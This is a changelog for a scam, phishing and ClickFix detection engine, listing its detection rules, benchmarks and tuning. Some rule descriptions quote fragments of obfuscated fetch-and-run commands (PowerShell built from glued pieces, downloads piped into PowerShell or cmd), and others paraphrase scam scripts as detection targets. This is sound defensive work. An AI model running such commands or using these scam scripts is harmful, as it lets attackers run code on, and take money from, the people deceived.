- `msg.combo.long-con` (high): a pasted chat that shows a new contact (wrong number, moved to another app), investment talk (platform, inside tips, "I made $4,200 today") and a money step (start small, add more, pay to withdraw, crypto) together. The single stages are weak on their own: `msg.stranger-opener`, `msg.invest-talk`, `msg.small-start` (low) and `msg.deposit-pressure` (medium: "take a loan and invest").
- `analyzeMessage` already reads up to 100,000 characters, so a whole exported chat can be passed as one text; no new function is needed.

### Measured

- No new false alarms on the honest text messages of the dev split (2 of 2,268 and 2 of 2,434, as before). One existing golden verdict changed and stayed low.
- **Not measured:** real support-scam pages and real scam chats. No open, labelled set of either was found; the rules come from published descriptions (FTC, vendor write-ups) and from made-up examples in the rule tests.

## [0.1.6] - 2026-12-03

Message rules for the scams with the largest reported losses. The public API is unchanged; verdict changes are listed below and recorded in the golden outputs.

### Added (messages)

- `msg.withdrawal-fee` (high): "pay a tax / fee / deposit to withdraw or unlock your money" (fake trading platforms, task scams, prize fees).
- `msg.safe-account` (high): "move your money to a safe account" (bank and police impersonation). A warning that says banks *never* ask this is not flagged.
- `msg.bank-coaching` (high): "if the bank asks, say it is for …", "do not trust your bank".
- `msg.task-scam` (medium): prepaid tasks, orders for commission, "recharge to continue".
- `msg.apk-install` (medium): an Android app file (`.apk`) in a message, or "allow unknown sources". With an invitation, fine, parcel, prize or warning it becomes `msg.combo.apk-lure` (high): the "wedding invitation.apk" and "e-challan.apk" campaigns.
- `msg.secrecy` (low): "do not tell anyone", "stay on the call". With a payment, code or police story it becomes `msg.combo.secrecy-payment` (high). The standard "never tell this code to anyone" line of a real one-time-code message is skipped.
- **Urdu** patterns for the first time (account blocked, code request, prize, parcel, police case, new number, job offers, guaranteed profit) and **Arabic** patterns for the same rules; more Indonesian (code request, arrest letter, daily profit) and Roman Hindi/Urdu.
- `msg.remote-access` in Spanish, Portuguese, French, Indonesian, Hindi/Urdu and Arabic; `msg.authority-threat` sees "a parcel in your name contains drugs" and "money laundering case"; `msg.move-to-chat` sees "join our Telegram group".
- Translations of the new high-level findings in all seven languages (machine translations, as before).

### Measured

- No new false alarms: 2 of 2,268 and 2 of 2,434 honest text messages flagged in the dev split, the same as 0.1.5.
- **Not measured:** how many real scam messages of these kinds the rules catch. The public SMS sets are English spam from 2012 and contain none of these scripts; detections there are unchanged (37 of 316, 59 of 211). No open, labelled set of Urdu, Arabic or Indonesian scam messages was found. The patterns were written from published descriptions of the scams and are unreviewed by native speakers.

## [0.1.5] - 2026-12-03

Roadmap release. The public API is unchanged. Verdict changes are listed below, have rule test cases and are recorded in the golden outputs.

### Added (commands)

- `cmd.ps.built-command-name` (high): the command name is glued together from pieces or character codes and then run (`&('ir'+'m') … | &('ie'+'x')`).
- `cmd.ps.stdin-exec` (medium): output piped into a new PowerShell or cmd (`irm … | powershell -`, `curl … | cmd`).
- `cmd.win.wildcard-binary` (high): a program found by wildcard and run (`for %c in (c?rl.?xe) do @%c …`).
- `cmd.win.start-exe` also sees `Start-Process $file`; `cmd.ps.hidden-window` also sees `ShowWindow($h, 0)`.
- 44 more known installers (SDKMAN!, zoxide, Pi-hole, Foundry, GHCup, Zed, rclone, pixi, Pulumi, chezmoi, Oh My Posh, aider, …). Each address was checked against the project's own install page.

### Changed (links)

- Web-archive links (`web.archive.org`, `archive.ph`, `archive.today`, `archive.is`) are judged by the page they wrap: an archived `paypal.com/signin` is fine, an archived look-alike is still reported.
- Official domains: `google.org` (served by Google's name servers) and `santanderbank.com` (linked from santander.com). `adobedtm.com` and `behance.net` stay unlisted.

### Benchmarks

- The ClickFix Observer payloads are now split by template: one half may be read for tuning, the other stays unread. A second, held-out set of 50 legitimate install commands (`bench/legit-installers-2.json`).
- Unread half of the ClickFix templates: 88.5% → 89.2% of payloads flagged (33 of 44 templates). Half used for tuning: 98.9%.
- Second installer set, run once before any change: **39 of 50 honest install commands flagged**. After adding their hosts to the list: 1 of 50. See BENCHMARKS.md for what that does and does not show.
- Earlier test sets are unchanged, except PhreshPhish false alarms 98 → 96.

## [0.1.4] - 2026-12-03

Roadmap release. The public API is unchanged. Verdict changes are listed below, have rule test cases and are recorded in the golden outputs.

### Added

- `secret.generic-key` (medium): a name containing "key", "secret" or "token" with a long machine-made value (`Key = 90851933d4d3…`, `"session_token": "Wblj06fd…"`). Public keys, ids, fingerprints, counting test vectors (`000102…`) and word labels are skipped. Tuned on the CredData dev half; test half recall 33.9% → 41.3% at 73.1% precision.
- Held-out benchmark split (`bench:public -- --split holdout`): ClickFix Observer report payloads (931), a ClickFix command catalog (52), ClickGrab reports after 2026-02, the OpenPhish feed of 2026 (17,801 links) and 60 legitimate install commands (`bench/legit-installers.json`). Run once with the 0.1.3 rules before any change.
- Benign links from legitimate e-mail (SpamAssassin ham corpus) in the dev and test splits.
- `bench:creddata -- --missed <n>`: sample missed credentials from the dev half.

### Changed (links)

- `url.email-in-url` is a warning (medium) when the fragment is only an e-mail address or its Base64 form (`…/login#you@example.com`); it now also sees an address as the last part of the path (low).
- `url.embedded-url` also follows a whole link inside the path (`/go/https://example.net/x`).
- "gmail" counts as the brand only at the start of a word (`enigmail`, `checkingmail` are fine).
- Official domains from public registry (RDAP) records: `images-amazon.com`, `a2z.com`, `citibankonline.com`, `capitaloneshopping.com`. `google.org`, `santanderbank.com`, `adobedtm.com` and `behance.net` stay unlisted: their registrant is hidden.

### Results (BENCHMARKS.md)

- Fresh data: 93.4% of 931 ClickFix payloads flagged (50 of 76 templates), 18.7% of 2026 phishing links, 0.04% of legitimate e-mail links, 19 of 60 legitimate install commands.
- PhreshPhish test split: phishing links flagged 6.9% → 7.5%, false alarms 102 → 98 (third run of this data).

## [0.1.3] - 2026-12-03

False-alarm release. The public API is unchanged. Verdicts change only as listed; every change has rule test cases and the golden outputs were updated on purpose. Tuned only on the public dev split, the PhreshPhish train split and the CredData dev half; before / after numbers are in BENCHMARKS.md.

### Changed (links)

- Official domains with a source: all Google search domains from `https://www.google.com/supported_domains` (`google.com.tw`, `google.am`, …) and Microsoft cloud domains from the Microsoft 365 endpoint lists (`onmicrosoft.com`, `azure.net`, `office365.us`, `sharepoint.cn`, …).
- A brand keyword no longer counts inside an unrelated word (`amazonas`, `revolution`, `openair`), and `icloud` / `gcash` only at the start of a word (`huaweicloud`, `t1cloud` are fine). Generic keywords (`messenger`, `appstore`) need an action word such as "login" beside them.
- Domains that are a brand's whole name on another ending (`cloud.com`) and infrastructure labels (`yastatic.net`) are no longer look-alikes. Google's own country domains are no longer "brand domain in a subdomain".
- Brand names in subdomains of fan, download and review sites (`roblox.fandom.com`) are ignored.
- `url.executable-path`: a path ending in `.com` is no longer a program file (it is nearly always a domain name on a review or coupon site).
- `url.brand-in-path` stays low in a long article-style address unless the path ends in a script or HTML file.

### Changed (secrets)

- `secret.password-assignment` skips code on the right-hand side (types, variables, calls, member assignments), stand-in words and phrases, and short values where a private key is expected.
- `secret.connection-string` skips documentation logins such as `user:password@` and `foo:bar@`.

### Added

- Translations of `msg.combo.threat-callback` in es, fr, pt, id, hi, ar and ur (machine translated, like the rest; native review still wanted).
- Benchmark tooling: `bench:phreshphish -- --split train --misses <n>` and `bench:creddata -- --samples <n>` for tuning on the tuning halves only.
- `.github/dependabot.yml`: monthly grouped updates with a 7-day cooldown.

### Results

- False alarms: Tranco 0.52% → 0.38%, PhiUSIIL 0.12% → 0.07%, PhreshPhish 0.26% → 0.11%; CredData wrongly flagged lines 6,056 → 1,457 (precision 41.3% → 72.4%).
- Cost: PhreshPhish phishing links flagged 8.4% → 6.9% (links that 0.1.2 flagged only because their path ended in `.com`), CredData recall 27.9% → 25.0%.

## [0.1.2-benchmarks] - 2026-12-02

### Added (benchmarks only; no change to the engine or its verdicts)

- **PhreshPhish** benchmark (`bench/phreshphish.ts`): the official test split (168,060 URLs) read by column over HTTP range requests, without the page HTML. Link-only recall 8.4% at a 0.26% false-positive rate; average precision 0.541 on the 24% benchmark and 0.007 at a 0.05% phishing rate.
- **CredData** benchmark for `scanSecrets` (`bench/creddata.ts`): all 337 repositories, 11,030 labelled files, 17.0 million lines, fetched with blob-less git requests. Precision 41.3%, recall 27.9%, F1 0.333; fixed-format secrets are found with about 95% precision, `secret.password-assignment` and `secret.connection-string` cause 98% of the false alarms.
- Both were run once with the rules frozen at 0.1.2 (`src/` SHA-256 unchanged). Results and limits are in BENCHMARKS.md.
- Dev dependency `hyparquet` (Parquet reader, MIT, no dependencies) for the PhreshPhish fetch.

## [0.1.2] - 2026-11-26

Low-resource and honest-benchmark release. The public API is unchanged (additive only); verdicts are unchanged except for the three SMS rule changes below, which are recorded in the golden outputs.

### Fixed (performance and robustness)

- **Super-linear regular expressions.** End-anchored runs (`/x+$/`) that V8 retries from every position were quadratic on long hostile input: `hostInfo`'s `/\.+$/` took 13-46 s on a 90,000-character host name (every analyzer that parses a link was affected), `base64ToBytes`' `/=+$/` 3.5-7.6 s on a Bing tracking link padded with `=`, plus `/[\s.]+$/` and `/\s{5,}\.ext$/` in `analyzeDownload`, the trailing-punctuation trim of `extractUrls` and the installer-URL trim of `analyzeCommand`. All are now linear loops (`trimEndWhile`); the Base64-blob pattern got a run-start look-behind. Worst regex-bait case on the test laptop: 18 s (37 s under load) to 7 ms; see docs/PERFORMANCE.md.
- Long inputs no longer re-scan the text once per keyword: host and path brand checks, `brandInLabel`, the URL finder (skipped when no `://`, `www.` or `.xx` exists), the page analyzer's command-line scan and the private-key pattern (header-only branch when there is no PEM footer).

### Changed (performance; same verdicts)

- **Literal pre-filters** (`src/core/prefilter.ts`): every rule pattern's required literals are derived from its source; a pattern whose literals are absent is skipped without being compiled or run. Long texts use a trigram bitmap. The best clause per pattern is precomputed into `src/rules/prefilters.generated.ts` (`pnpm run prefilters:update`; a test fails when it is stale). A property test checks that no pattern ever matches a text its pre-filter rejected.
- First calls in a fresh process: all eight analyzers together 94 → 51 ms; highest typical p95 934 → 653 µs.
- `normalizeForMatch` rewritten with typed arrays and whole-string fast paths (identical output, checked against the 0.1.1 code): 90 KB of text 12 ms → 1.9 ms (ASCII), 48 ms → 3.4 ms (Hindi).
- URL checks: official-brand lookups cached per host, `platformOf` indexed by host suffix, bag-distance lower bound before edit distance, loop invariants hoisted.
- Browser bundles are minified; licence texts of bundled third-party code are in `dist/safetycatch-engine.LICENSES.txt`. `tsc` emits only `.d.ts` files (the per-file `.js` modules were unreachable through `exports`). `dist/cli.js` is now a small launcher that enables Node's compile cache (`module.enableCompileCache()`, silently skipped where unavailable) and loads `dist/cli-main.js`, which imports the engine bundle instead of embedding a second copy. `dist/` shrank from 3.1 MB to 1.8 MB.

### Changed (detection, tuned on the public dev split only)

- `msg.prize`: "awarded / won / selected to receive … prize, cash, bonus … call, claim, txt" lures, including text-speak.
- `msg.account-threat`: "card has been de-activated", "account will block / will be blocked / will be closed".
- New silent signal `msg.callback-number` (asks you to call or message a phone number) and combo `msg.combo.threat-callback` (high): an account or card scare plus a number to call. English title only for now (other languages fall back to English).
- Effect on the dev split: smishing recall 11.8% → 28.0%, UCI spam recall 5.1% → 11.7%, no new false alarms.

### Added

- `BENCHMARKS.md`: results on public data (PhiUSIIL, Tranco, UCI SMS, Mishra & Soni, NL2Bash, tldr-pages, Atomic Red Team, ClickGrab) with a frozen-rules protocol, Wilson intervals, detection rate at 1% / 0.1% FPR, precision at realistic prevalence and published comparators. It replaces the self-corpus headline. Harness: `bench/` (`bench:fetch`, `bench:public`, `bench:perf`).
- Golden outputs (`test/golden/`, `pnpm run golden:update`): level, score and rule ids of every analyzer on about 1,500 inputs; stores only input hashes.
- `docs/PERFORMANCE.md`; Knip (`pnpm run knip`, CI job on ubuntu); `noUnusedLocals` and `noUnusedParameters`.

### Removed

- Dead code found by Knip (`brandById`, `CONFUSABLE_COUNT`, `isConfusableChar`, `rulesFor`, the unused `HostInfo.labels` field) and the `export` of 20 module-internal helpers. None of them was part of the package's public API.

### Changed (tooling)

- Switched from npm to pnpm 11 (`packageManager: pnpm@11.29.0`, `pnpm-lock.yaml`). pnpm keeps one shared copy of each package on disk and hard-links it into every project, which cut the suite's dependency footprint on a development PC. pnpm 11 is used because it is plain JavaScript; pnpm 12 ships an unsigned native executable. Dependency install scripts are not allowed to run (`pnpm-workspace.yaml`). Package scripts chain with `node --run`.
- CI uses `pnpm/action-setup` and current pinned versions of `actions/checkout` and `actions/setup-node`.

## [0.1.1] - 2026-11-26

Fix round for the 21 issues reported by the seven tools that use the engine (suite `docs/ENGINE-FEEDBACK.md`). The public API is unchanged; everything new is additive.

### Changed (performance)

- Cold start (issues 1, 7, 12): phrase patterns are compiled lazily on first use and no longer use Unicode-property classes (`\p{L}` cost about 7 ms per regex in V8); script tables replace `\p{Script=…}` lookups; `notAfter` rules no longer rebuild regexes on every call. The package entry point is now a single bundled ES module (`dist/safetycatch-engine.js`) and the CLI is bundled too. Fresh Node process, dist build: import 370 ms → 40–60 ms, first `analyzeMessage` 700 ms → about 50 ms, first `analyzePageText` 410 ms → about 25 ms, import plus first call of all analyzers 2.3 s → about 0.25 s.

### Added

- `qr.dangerous-link`: `javascript:`, `vbscript:`, `data:`, `file:`, `search-ms:` and other handler payloads in QR codes are high or critical (issue 2).
- `analyzeMessage` runs `analyzeAuthFlow` on every link (device-code links in messages are high) and classifies app links (`tg://login`, `sgnl://linkdevice`, `upi:`, `wc:` …) like QR payloads, listed in `meta.appLinks` (issues 3, 4). `extractUrls(text, limit, { appLinks: true })` returns them with `kind: 'app'`.
- `AuthContext.via: 'message' | 'qr'` and rule `auth.device-code.from-qr`.
- Command rules `cmd.sensitive-file`, `cmd.credential-dump`, `cmd.combo.credential-exfil` (credential files, keys, wallets or browser profiles sent to the network are critical; issue 10) and `cmd.combo.hidden-encoded` (hidden window plus encoded command is high even when the payload looks harmless; short `-EncodedCommand` values are now decoded; issue 17).
- Page rules `page.download-run`, `page.bypass-warning`, `page.combo.download-lure` (issue 13). Download-and-run steps are context only (low), also on user-content platforms such as GitHub Pages, Google Sites, Vercel or shared AI chats. The combo is high only with a real lure signal: a warning bypass ("Run anyway", "More info" on the SmartScreen box, turning off antivirus, Defender or SmartScreen), fake-fix framing ("to fix this error", "your browser/player is out of date", "update required"), or ClickFix key steps (opening Run, Terminal or File Explorer plus a paste step). "Never turn off your antivirus" and "If your browser is out of date, …" do not count. `page.ugc-host` and `page.download-run` weigh 10.
- `secret.bearer-token` for opaque `Authorization: Bearer/Token/Basic` values (issue 9).
- `scanSecrets(text, { redactMinSeverity })` (issue 15).
- Brand findings carry `params.official`; verdicts carry `meta.brand = { id, name, officialDomains }` (issue 14).
- Exported frozen tables `PLATFORMS`, `SHORTENERS`, `REDIRECTORS`, `RISKY_TLDS`, `MESSAGE_HOSTS`, `AD_CLICK_HOSTS`, `FREE_EMAIL_DOMAINS`, `BRANDS`, `DEVICE_CODE_ENDPOINTS`, `OAUTH_ENDPOINTS`, `SCOPE_RISKS`, `FIRST_PARTY_CLIENTS`, `KNOWN_INSTALLERS`, and helpers `platformOf`, `matchAuthEndpoint` (issue 18).
- QR advice keys `advice.qr.dont-open`, `advice.qr.caution` (translated) (issue 6).
- Cold-start test (fresh Node process) and regression tests for every issue.

### Fixed

- Official multi-domain brands no longer trigger brand findings (`githubcopilot.com`, `github.blog`, `amazoncognito.com`, `awsapps.com`, `sharepointonline.com`, `hotmail.<cc>`, …) (issue 8).
- Plain http plus an unusual port can no longer reach high: URL verdicts without a high finding are capped at medium, and `url.insecure-http` is not counted again next to `url.password-insecure` (issue 16).
- `cmd.fake-verification-text` is low on its own; with any command it still triggers the critical ClickFix combo (issue 19).
- `analyzeCommand` caps verdicts resting only on `url.*` findings at medium and marks bare links with `meta.bareLink` (issue 20).
- Finding params are clean values (`amount: '0.01'`, `payee: 'Tea Stall'`, `ext: 'exe'`, `kind: 'lookalike-chars'`), trimmed and without glued punctuation. Optional fragments with their own spacing live in template-only params ending in `Text` (`amountText: ' (amount 20 INR)'`, `cityText: ' in SAO PAULO'`, `referrerText`, `domainText`, `kindText`, `securityText`, …), so text renders as "Tea Stall (amount 20 INR)" and "LOJA EXEMPLO in SAO PAULO" in every locale, with no empty brackets when a value is missing (issue 5).
- QR verdicts for non-links no longer advise about "this link" (issue 6).
- Redacting a quoted value keeps the quotes, so redacted JSON stays valid (issue 9).
- `translate()` keeps unfilled `{placeholders}` visible; `localize()` keeps the complete English text when a translation would need a missing value (issue 21).
- Turkish dotted capital İ now matches lower-case patterns.
- README documents what `extractUrls` returns (issue 11).

## [0.1.0] - 2026-11-26

### Added

- Public API: `analyzeUrl`, `analyzeCommand`, `analyzePageText`, `analyzeAuthFlow`, `analyzeQrPayload`, `scanSecrets`, `analyzeDownload`, `analyzeMessage`, `localize`, `ENGINE_VERSION`, plus helpers (`registrableDomain`, `decodePowerShellEncoded`, `maxLevel`, `listRules`, …).
- Declarative rule set (CC-BY-4.0) covering ClickFix/FileFix commands, multilingual paste-and-run page instructions, device-code and OAuth consent phishing, URL look-alikes and trusted-platform lures, QR payloads (device linking, UPI, EMVCo/Pix, crypto, WalletConnect, OTP), secrets and personal data, risky downloads and scam messages.
- Noisy-OR scoring with combo rules that absorb their components; documented level thresholds.
- Message catalogs: English plus machine-translated es, fr, pt, ar, hi, ur, id.
- `safetycatch` CLI with JSON output, localisation and exit codes.
- ESM build with type declarations and single-file browser bundles (ESM and IIFE).
- Test suite with per-rule positive/negative cases, labelled attack and false-positive corpus, fuzzing, ReDoS bait and timing tests; `npm run bench`.
